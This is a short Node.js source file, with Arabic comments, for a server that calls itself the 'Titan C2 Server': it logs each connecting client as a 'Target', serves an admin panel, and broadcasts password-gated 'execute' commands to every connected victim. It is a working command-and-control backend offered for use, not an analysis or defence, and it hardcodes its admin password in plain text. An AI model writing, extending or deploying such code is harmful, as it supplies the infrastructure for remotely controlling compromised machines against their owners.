const express = require('express');
const app = express();
const http = require('http').createServer(app);
const io = require('socket.io')(http);
const path = require('path');

app.use(express.static('public'));

// صفحة الأدمن للتحكم
app.get('/admin-panel', (req, res) => {
    res.sendFile(path.join(__dirname, 'public/admin.html'));
});

io.on('connection', (socket) => {
    console.log('Target Active! 💀 ID: ' + socket.id);

    // استقبال الأوامر من صفحة الأدمن بشرط الباسورد
    socket.on('admin_command', (data) => {
        if (data.pass === '15102009') {
            io.emit('execute', { action: data.action });
            console.log('Order Executed: ' + data.action);
        } else {
            console.log('Access Denied: Wrong Password');
        }
    });

    socket.on('disconnect', () => {
        console.log('Target Offline.');
    });
});

// تعديل البورت ليعمل على الاستضافات السحابية
const PORT = process.env.PORT || 3000;
http.listen(PORT, () => { 
    console.log('Titan C2 Server is Live on Port: ' + PORT); 
});
